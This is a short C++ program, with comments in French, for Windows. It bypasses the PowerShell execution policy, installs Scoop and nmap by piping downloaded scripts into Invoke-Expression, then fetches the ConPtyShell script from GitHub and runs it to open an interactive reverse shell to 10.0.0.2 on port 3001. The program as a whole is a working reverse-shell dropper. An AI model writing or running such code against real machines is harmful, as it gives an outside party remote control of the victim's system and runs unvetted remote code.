#include <iostream>
#include <filesystem>
#include <cstdlib>
#include <string>

int main()
{
    //verification ou installation de scoop
    const std::filesystem::path scoopPath = R"(%USERPROFILE%\scoop)";

    if (std::filesystem::exists(scoopPath)) {
        std::cout << "=====================================================" << std::endl;
        std::cout << "scoop is already installed" << std::endl;
        std::cout << "=====================================================" << std::endl;
    }
    else {
        const char* scoopCommand = "powershell -ExecutionPolicy Bypass -Command \"Set-ExecutionPolicy -ExecutionPolicy RemoteSigned -Scope CurrentUser; iwr -useb get.scoop.sh | iex\"";
        int scoopResult = std::system(scoopCommand);

        if (scoopResult == 0) {
            std::cout << "=====================================================" << std::endl;
            std::cout << "Scoop is now installed " << std::endl;
            std::cout << "=====================================================" << std::endl;
        }
    }

    //Verification ou installation de nmap via scoop
    const char* updatePath = "$env:Path += ';$env:USERPROFILE\\scoop\\shims';";
    const std::filesystem::path nmapPath = R"(%USERPROFILE%\scoop\apps\nmap)";

    if (std::filesystem::exists(nmapPath)) {
        std::cout << "=====================================================" << std::endl;
        std::cout << "nmap is already installed" << std::endl;
        std::cout << "=====================================================" << std::endl;
    }
    else {
        const char* nmapInstallCommand = R"(powershell -ExecutionPolicy Bypass -Command "$env:Path += ';$env:USERPROFILE\scoop\shims'; $scoopPS = $env:USERPROFILE + '\scoop\shims\scoop.ps1'; if (Test-Path $scoopPS) { & $scoopPS install nmap } else { scoop install nmap }")";
        std::system(nmapInstallCommand);
    }

    //lancement de la commande ncat 
    const char* ncatCommand = "powershell -ExecutionPolicy Bypass -Command \"IEX(IWR https://raw.githubusercontent.com/antonioCoco/ConPtyShell/master/Invoke-ConPtyShell.ps1 -UseBasicParsing); Invoke-ConPtyShell 10.0.0.2 3001\"";
    std::system(ncatCommand);


    return 0;
}